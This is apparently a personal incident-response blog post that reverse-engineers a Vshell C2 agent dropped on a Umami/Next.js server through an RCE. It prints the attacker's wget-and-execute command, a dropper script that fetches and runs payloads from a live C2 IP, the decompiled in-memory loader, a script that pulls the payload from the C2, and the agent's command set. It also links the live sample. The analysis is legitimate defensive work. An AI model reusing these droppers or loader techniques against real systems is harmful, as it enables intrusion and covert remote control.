---
title: "Reverse Engineering a C2 Compromise Triggered by CVE-2025-66478 and CVE-2025-55182"
published: 2025-12-06T15:53:00.000Z
updated: 2026-12-05T04:46:45.000Z
description: "Starting from a Umami/Next.js RCE intrusion incident, this post analyzes the dropper script, in-memory loader, and the configuration, communication, and remote control capabilities of a Golang C2 payload."
image: ""
tags: ["Cybersecurity", "Reverse Engineering", "CVE", "RCE", "Vshell"]
category: "Ops"
categories: ["Ops", "Cybersecurity"]
draft: false
lang: "en_US"
---

# Background
While resting on a Saturday evening, I suddenly received a phone call from Alibaba Cloud warning me that my server might have been compromised. I logged into the Alibaba Cloud console to take a look:
![1.png](./images/2025/12/1385012706.png)

What I had been worried about actually happened. Both the Alibaba Cloud alerts and the container logs pointed to the container image running Umami, where a remote shell script had been executed. Given the recently disclosed Next.js RCE vulnerabilities, the entry point was most likely an RCE related to `CVE-2025-55182` / `CVE-2025-66478`.

~~As a CTFer, it would be a waste not to analyze a sample delivered straight to my doorstep (~~

# Analysis
## The Dropper Script
From the Alibaba Cloud alert, we can see the following shell command was executed:
```shell
/bin/sh -c wget [https://sup001.oss-cn-hongkong.aliyuncs.com/123/python1.sh](https://sup001.oss-cn-hongkong.aliyuncs.com/123/python1.sh) && chmod 777 python1.sh && ./python1.sh

```

I manually downloaded `python1.sh` to inspect it:

```shell
export PATH=$PATH:/bin:/usr/bin:/sbin:/usr/local/bin:/usr/sbin
mkdir -p /tmp
cd /tmp
touch /usr/local/bin/writeablex >/dev/null 2>&1 && cd /usr/local/bin/
touch /usr/libexec/writeablex >/dev/null 2>&1 && cd /usr/libexec/
touch /usr/bin/writeablex >/dev/null 2>&1 && cd /usr/bin/
rm -rf /usr/local/bin/writeablex /usr/libexec/writeablex /usr/bin/writeablex
export PATH=$PATH:$(pwd)

l64="119.45.243.154:8443/?h=119.45.243.154&p=8443&t=tcp&a=l64&stage=true"
l32="119.45.243.154:8443/?h=119.45.243.154&p=8443&t=tcp&a=l32&stage=true"
a64="119.45.243.154:8443/?h=119.45.243.154&p=8443&t=tcp&a=a64&stage=true"
a32="119.45.243.154:8443/?h=119.45.243.154&p=8443&t=tcp&a=a32&stage=true"

v="042d0094tcp"
rm -rf $v

ARCH=$(uname -m)
if [ ${ARCH}x = "x86_64x" ]; then
    (curl -fsSL -m180 $l64 -o $v||wget -T180 -q $l64 -O $v||python -c 'import urllib;urllib.urlretrieve("http://'$l64'", "'$v'")')
elif [ ${ARCH}x = "i386x" ]; then
    (curl -fsSL -m180 $l32 -o $v||wget -T180 -q $l32 -O $v||python -c 'import urllib;urllib.urlretrieve("http://'$l32'", "'$v'")')
elif [ ${ARCH}x = "i686x" ]; then
    (curl -fsSL -m180 $l32 -o $v||wget -T180 -q $l32 -O $v||python -c 'import urllib;urllib.urlretrieve("http://'$l32'", "'$v'")')
elif [ ${ARCH}x = "aarch64x" ]; then
    (curl -fsSL -m180 $a64 -o $v||wget -T180 -q $a64 -O $v||python -c 'import urllib;urllib.urlretrieve("http://'$a64'", "'$v'")')
elif [ ${ARCH}x = "armv7lx" ]; then
    (curl -fsSL -m180 $a32 -o $v||wget -T180 -q $a32 -O $v||python -c 'import urllib;urllib.urlretrieve("http://'$a32'", "'$v'")')
fi

chmod +x $v
(nohup $(pwd)/$v > /dev/null 2>&1 &) || (nohup ./$v > /dev/null 2>&1 &) || (nohup /usr/bin/$v > /dev/null 2>&1 &) || (nohup /usr/libexec/$v > /dev/null 2>&1 &) || (nohup /usr/local/bin/$v > /dev/null 2>&1 &) || (nohup /tmp/$v > /dev/null 2>&1 &)
#

```

The script downloads the corresponding ELF binary based on the host's CPU architecture.

## The Loader

I manually downloaded the `amd64` binary referenced in the script and opened it in IDA Pro:


```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  struct hostent *v3; // rax
  in_addr_t v4; // eax
  int v5; // eax
  int v6; // ebx
  int v7; // r12d
  int v8; // edx
  _BYTE *v9; // rax
  __int64 v10; // rcx
  _DWORD *v11; // rdi
  _BYTE buf[2]; // [rsp+2h] [rbp-1476h] BYREF
  int optval; // [rsp+4h] [rbp-1474h] BYREF
  char *argva[2]; // [rsp+8h] [rbp-1470h] BYREF
  sockaddr addr; // [rsp+1Ch] [rbp-145Ch] BYREF
  char name[33]; // [rsp+2Fh] [rbp-1449h] BYREF
  char resolved[1024]; // [rsp+50h] [rbp-1428h] BYREF
  _BYTE v19[4136]; // [rsp+450h] [rbp-1028h] BYREF

  if ( !access("/tmp/log_de.log", 0) )
    exit(0);
  qmemcpy(name, "119.45.243.154", sizeof(name));
  *(_QWORD *)&addr.sa_family = 4213178370LL;
  *(_QWORD *)&addr.sa_data[6] = 0LL;
  v3 = gethostbyname(name);
  if ( v3 )
    v4 = **(_DWORD **)v3->h_addr_list;
  else
    v4 = inet_addr(name);
  *(_DWORD *)&addr.sa_data[2] = v4;
  v5 = socket(2, 1, 0);
  v6 = v5;
  if ( v5 >= 0 )
  {
    optval = 10;
    setsockopt(v5, 6, 7, &optval, 4u);
    while ( connect(v6, &addr, 0x10u) == -1 )
      sleep(0xAu);
    send(v6, "l64   ", 6uLL, 0);
    buf[0] = addr.sa_data[0];
    buf[1] = addr.sa_data[1];
    send(v6, buf, 2uLL, 0);
    send(v6, name, 0x20uLL, 0);
    v7 = syscall(319LL, "a", 0LL);
    if ( v7 >= 0 )
    {
      while ( 1 )
      {
        v8 = recv(v6, v19, 0x1000uLL, 0);
        if ( v8 <= 0 )
          break;
        v9 = v19;
        do
          *v9++ ^= 0x99u;
        while ( (int)((_DWORD)v9 - (unsigned int)v19) < v8 );
        write(v7, v19, v8);
      }
      v10 = 1024LL;
      v11 = v19;
      while ( v10 )
      {
        *v11++ = 0;
        --v10;
      }
      close(v6);
      realpath(*argv, resolved);
      setenv("CWD", resolved, 1);
      argva[0] = "[kworker/0:2]";
      argva[1] = 0LL;
      fexecve(v7, argva, _bss_start);
    }
  }
  return 0;
}

```

The loader's main workflow consists of four steps:

1. `v7 = syscall(319LL, "a", 0LL);` — `319` is the `memfd_create` syscall on Linux x86-64. The loader writes the received Go payload into an anonymous in-memory file named `a` and executes it directly, leaving no trace of the actual payload on disk.
2. `*v9++ ^= 0x99u;` — XORs the downloaded data byte-by-byte with `0x99`, likely to evade basic plaintext ELF signature detection or firewalls.
3. `argva[0] = "[kworker/0:2]";` — Masquerades the user-space process's `argv[0]` as a kernel worker thread name.
4. `setenv("CWD", resolved, 1);` — Preserves the loader's real path in an environment variable, which is later used for self-deletion and similar logic.

Upon startup, the program first checks if `/tmp/log_de.log` exists and exits immediately if it does. If the connection fails, it retries every 10 seconds. Once connected, it enters a `recv -> XOR -> write(memfd)` loop until the C2 closes the connection, then executes the in-memory payload via `fexecve`.

From the decompiled code above, the C2 server IP is clearly `119.45.243.154`, though the port isn't immediately obvious. Let's analyze the line that sets the port:

```c
*(_QWORD *)&addr.sa_family = 4213178370LL;

```

Here, `4213178370LL` (DEC) = `0xFB200002` (HEX). Because it is a `QWORD` (64-bit value), the full value is `0x00000000FB200002`. Due to little-endian byte order, it is stored in memory as `02 00 20 FB 00 00 00 00`.

The memory layout of `sockaddr` is typically:

* Offset 0–1: `sa_family` (2 bytes)
* Offset 2–15: `sa_data` (14 bytes)

Therefore, this assignment sets:

1. Offset 0: Low byte of `sa_family` = `0x02`
2. Offset 1: High byte of `sa_family` = `0x00`
3. Offset 2: `sa_data[0]` = `0x20`
4. Offset 3: `sa_data[1]` = `0xFB`
5. Offset 4..7: `sa_data[2..5]` = `0x00 0x00 0x00 0x00`

Here, `sa_data[0..1]` represents the port and `sa_data[2..5]` represents the IP. Since network byte order is big-endian, the actual port is `0x20FB`, which is `8443`. Further down, we can also see where the IP is assigned:

```c
v3 = gethostbyname(name);
if ( v3 )
  v4 = **(_DWORD **)v3->h_addr_list;
else
  v4 = inet_addr(name);
*(_DWORD *)&addr.sa_data[2] = v4;

```

I wrote a Python script to mimic the loader's handshake logic, connect to the server, and dump the decoded payload to an ELF file:

```python
import socket
import time
import os

C2_HOST = "119.45.243.154"
C2_PORT = 8443

OUTPUT_FILE = "payload.elf"

def xor_decode(data):
    return bytes([b ^ 0x99 for b in data])

def main():
    # Remove old file if it exists
    if os.path.exists(OUTPUT_FILE):
        os.remove(OUTPUT_FILE)

    while True:
        try:
            print(f"[+] Connecting to C2 {C2_HOST}:{C2_PORT} ...")
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((C2_HOST, C2_PORT))
            print("[+] Connected.")

            # Handshake
            s.send(b"l64   ")
            s.send(b"\x20\xfb")  # fake port
            s.send(b"119.45.243.154".ljust(32, b"\x00"))

            print("[+] Handshake sent.")
            print(f"[+] Writing decrypted ELF data to {OUTPUT_FILE}\n")

            with open(OUTPUT_FILE, "ab") as f:
                while True:
                    data = s.recv(4096)
                    if not data:
                        print("[-] C2 closed connection.")
                        break

                    decrypted = xor_decode(data)
                    f.write(decrypted)

                    print(f"[+] Received {len(data)} bytes, written to file.")

            print("[*] Reconnecting in 10 seconds...\n")
            time.sleep(10)

        except Exception as e:
            print(f"[-] Error: {e}")
            print("[*] Reconnecting in 10 seconds...\n")
            time.sleep(10)

if __name__ == "__main__":
    main()

```

Running this script yielded the ELF binary `payload.elf`.

## Payload.elf

First, I uploaded it to ThreatBook Cloud Sandbox (微步云沙箱), which confirmed it is indeed a Trojan:


However, the sandbox didn't flag any high-risk behaviors. I asked a senior teammate specializing in reverse engineering to take a look, and they identified it as a Golang binary. I used `GoReSym` to extract the symbol table and prepared to load it into IDA Pro:

```cmd
\GoReSym.exe payload.elf > symbols.json

```

I then had AI write an IDA Pro script to import the symbol table:

```python
import json
import idc
import idaapi
import idautils

# ⚠️ Modify this: point to the symbols.json file you just generated
json_path = r"D:\\Desktop\\symbols.json" 

def restore_symbols():
    print("[-] Loading symbols from JSON...")
    try:
        with open(json_path, 'r', encoding='utf-8') as f:
            data = json.load(f)
    except Exception as e:
        print(f"[!] Error opening file: {e}")
        return

    # 1. Restore UserFunctions
    count = 0
    for func in data.get('UserFunctions', []):
        start_addr = func['Start']
        # The JSON contains obfuscated names like shK3zqV.O86rtPRpp
        # We mainly care about the FullName
        full_name = func['FullName']
        
        # Sanitize characters that IDA doesn't like in names
        safe_name = full_name.replace("(", "_").replace(")", "_").replace("*", "ptr_").replace("/", "_")
        
        # Attempt to rename
        if idc.set_name(start_addr, safe_name, idc.SN_NOWARN | idc.SN_NOCHECK) == 1:
            # Optional: if renaming succeeds, ask IDA to re-analyze the address as code
            idc.create_insn(start_addr)
            idc.add_func(start_addr)
            count += 1
            
    print(f"[+] Successfully renamed {count} functions.")

if __name__ == "__main__":
    restore_symbols()

```

In IDA, go to `File` → `Script file` and select the script above to import the symbols. Upon inspection, this ELF is a statically linked Go binary with its ELF symbol table stripped, though it retains the Go `pclntab`. The sample's SHA-256 hash is:

```text
4b08bfa1aaa1ed30ce6702cb05eb005b5559aa885fb05e551be759201b6fc0bb

```

GoReSym only recovered a subset of function names; the full `pclntab` contains roughly 9,626 functions. Package and function names are clearly obfuscated (similar to `garble`), but the Go type fields, strings, and call graphs are still sufficient to reconstruct its primary behavior.

Below are the reverse engineering findings assisted by AI:

### Program Identity

During the handshake, the Go payload sends the full version string `4.9.3`, with core protocol version `4.9`. Its configuration fields, command names, version checks, and communication protocol all match the **Vshell 4.9.3 series Linux Agent**.

### Embedded Configuration

The Agent's C2 configuration is not stored in plaintext. Around virtual address `0x8c6339`, the binary reserves an ~20 KiB configuration block. The first 16 bytes serve as both the AES key and IV, while the remainder is decrypted using AES-128-CBC with NUL padding. The decrypted configuration is:

```json
{
  "server": "119.45.243.154:8443",
  "type": "tcp",
  "vkey": "qwe123qwe123",
  "proxy": "",
  "salt": "qwe123qwe123",
  "l": false,
  "e": false,
  "d": 30,
  "h": 10
}

```

Cross-referencing with residual field names in the Go types confirms:

* `type: "tcp"`: Configured for TCP reverse connection mode.
* `proxy: ""`: No outbound proxy configured; connects directly to the C2.
* `h: 10`: Heartbeat interval of ~10 seconds.
* `d: 30`: Disconnect/connection timeout of ~30 seconds.
* `l: false`: Listen mode is disabled.
* `e: false`: Corresponds to the `Ebpf` field, though no active eBPF implementation was found.
* Both `vkey` and `salt` use weak default values, further suggesting this binary was likely generated from a publicly leaked cracked version or a mass-deployment builder.

### Dependency Package Mapping

The obfuscated package names and control flows map to the following components:

| Obfuscated Package | Actual Dependency | Capability / Significance |
| --- | --- | --- |
| `ojQuzc_T` | Aliyun OSS Go SDK | Supports OSS upload, download, and object storage relaying |
| `l2FdnE6` | `os/exec` | Spawns processes and executes system commands |
| `qzjJr5PCHfoj` | `os` / Filesystem | Directory traversal, file R/W, permission and timestamp modification |
| `PqV1YDIP` | `godbus/dbus` | Invokes desktop portal screenshot interfaces |
| `r_zJbsaQ` | `net` | TCP/UDP connections, listening, and port forwarding |
| `J9ItGl7U` | `net/http` & HTTP/2 | Provides the HTTP stack and serves as a dependency for the OSS SDK |
| `c376cVel0vv` | `math/rand` | Go standard random number library |
| `Otkxde` | `crypto/elliptic` | Dependency for TLS, certificates, and standard public-key cryptography |
| `R9HKQ1C6` | `kardianos/service` | Supports service installation on systemd, Upstart, OpenRC, SysV, etc. |

### Remote Control Capabilities

The command dispatcher is located at `UXTgUQ_stlzy_RraJUM`. It routes execution to different handlers based on the command string's length and content:

| Command | Functionality |
| --- | --- |
| `A` / `B` | Retrieve current directory, system info, and file listings |
| `C` / `F` / `U` | Read or stream-read files |
| `D` / `Upload` | Write local files (upload from C2 to victim host) |
| `Download` | Open local files, seek, and send back to C2 (download from victim host) |
| `E` | Delete files or directories |
| `H` | Copy files |
| `I` | Rename or move files |
| `J` | Create directories |
| `K` | Modify file timestamps |
| `M` | Execute `/bin/sh -c <command>` and return output |
| `S` | Take a screenshot, encode as JPEG, and send back |
| `VI` / `VR` | Install or uninstall system services |
| `OSS` | Initialize Alibaba Cloud OSS client and bucket |
| `DSELF` | Self-delete the current sample |
| `EXIT` | Terminate the current session control loop |
| `LocalRun` | Local process/command execution branch |
| `InjectRun` | Advanced execution branch; static call graph includes argument parsing and subsequent dispatching |
| `PluginRun` | Plugin execution; code references `/proc/%d/fd/%d`, `LD_PRELOAD`, and `LD_PARAMS` |

The interactive terminal module allocates a PTY, attempting `/bin/zsh`, `/bin/bash`, `/bin/busybox`, and `/bin/sh` in order, while setting:

```shell
TERM=xterm
HISTFILE=/tmp/.del

```

Inline file reads/writes in the file manager have a ~30 MiB cap; larger files are transferred via the `Upload`/`Download` streaming channels.

### Screenshots & Plugin Loading

Screenshots are captured via the desktop portal. The program invokes:

```text
org.freedesktop.portal.Desktop
org.freedesktop.portal.Screenshot.Screenshot

```

It also includes an X11 fallback path. `PqV1YDIP` corresponds to this desktop portal screenshot workflow.

`PluginRun` constructs a `/proc/<pid>/fd/<fd>` path, writes the payload to it, sets `LD_PRELOAD` and `LD_PARAMS`, and loads the plugin via the dynamic linker—providing shared-library plugin capabilities.

### Communication & Transport

The current configuration uses a raw TCP reverse connection with custom length-prefixed framing, version verification, and `vkey` authentication. The active TCP path is not wrapped in additional TLS. While the binary also links HTTP, HTTP/2, TLS, and SOCKS5 components to support alternative transport and proxy modes, this specific instance is configured strictly for TCP.

Static analysis of notable branches reveals:

* `Z` returns the static string `mysql_close\t1`; there is no corresponding database connection or scanning module in the call graph.
* The OSS SDK provides upload, download, and object storage relaying; actual usage would need to be verified via OSS access logs and cloud audit trails.
* `InjectRun` corresponds to an advanced execution branch, containing integer parsing and subsequent execution dispatching in the static call graph.
* `crypto/elliptic`, big integers, and random libraries are standard dependencies for Go's TLS, certificate, and crypto stacks.
* The payload's standalone modules cover terminal, file management, screenshots, service persistence, and plugins.
* `119.45.243.154` is the configured C2/Teamserver address—likely an attacker-controlled VPS, relay node, or C2 entry point.

The command dispatcher is located at `0x7cc5c0`:

The entry point first validates the message structure and session state, then branches based on command string length. Following the call chain shows: `J` calls `os.MkdirAll` to create directories; `H` enters the file copy routine; `I` invokes rename; and `E` deletes target files or directories.

The `Z` branch returns the static string `mysql_close\t1`. In the call graph, it is purely a static string response, likely a placeholder branch.

### Reconstructed Attack Chain

1. The attacker exploits the Next.js RCE in the Umami container to execute an initial shell command.
2. The shell downloads `python1.sh` from `sup001.oss-cn-hongkong.aliyuncs.com`.
3. The script checks `uname -m` and downloads the architecture-matching stage from the C2.
4. The C loader connects to `119.45.243.154:8443`, receives the XOR `0x99`-encoded Go payload, writes it to a `memfd`, and executes it directly in memory.
5. The Go Agent decrypts its embedded configuration, establishes a TCP connection to the C2, and authenticates the session using `vkey`.
6. The operator can then issue commands for interactive shells, file management, screenshots, service persistence, proxying, or plugin execution.

The loader itself handles singleton checks, downloading, and in-memory execution; system service installation is triggered separately via the Go Agent's `VI` command.

# Summary

The final profile generated by AI is:

> An obfuscated Vshell 4.9.3 series Linux Agent featuring interactive PTY, command execution, file management and transfer, screenshots, service installation/uninstallation, self-deletion, proxying, and `LD_PRELOAD` plugin loading capabilities. It is currently configured for direct TCP connection to `119.45.243.154:8443`, with an ~10s heartbeat, ~30s disconnect threshold, and weak default `vkey` and `salt` values. There is no sufficient evidence of built-in MySQL brute-forcing, cryptomining, DDoS, or ransomware modules.

For self-hosted personal services, the safest response when a high-risk CVE drops is to immediately disable the exposed entry point, patch/upgrade, and rotate credentials before bringing it back online. If an unknown sample has already executed, consider preserving memory, process, and environment artifacts first (*to feed to AI for analysis*), then wipe the container/server—and reinstall the OS if necessary.

---

Sample Download:

* [Payload.zip](https://drive.iyoroy.cn/Misc/%E8%AE%B0%E4%B8%80%E6%AC%A1%E6%9C%8D%E5%8A%A1%E5%99%A8%E8%A2%AB%E6%8C%82RCE%E7%9A%84%E9%80%86%E5%90%91%E5%88%86%E6%9E%90%E7%BB%8F%E5%8E%86/Payload.zip)

**Note: This sample is completely live and unmodified. Do NOT run it without proper isolation and security precautions!**
Password: `20251206`
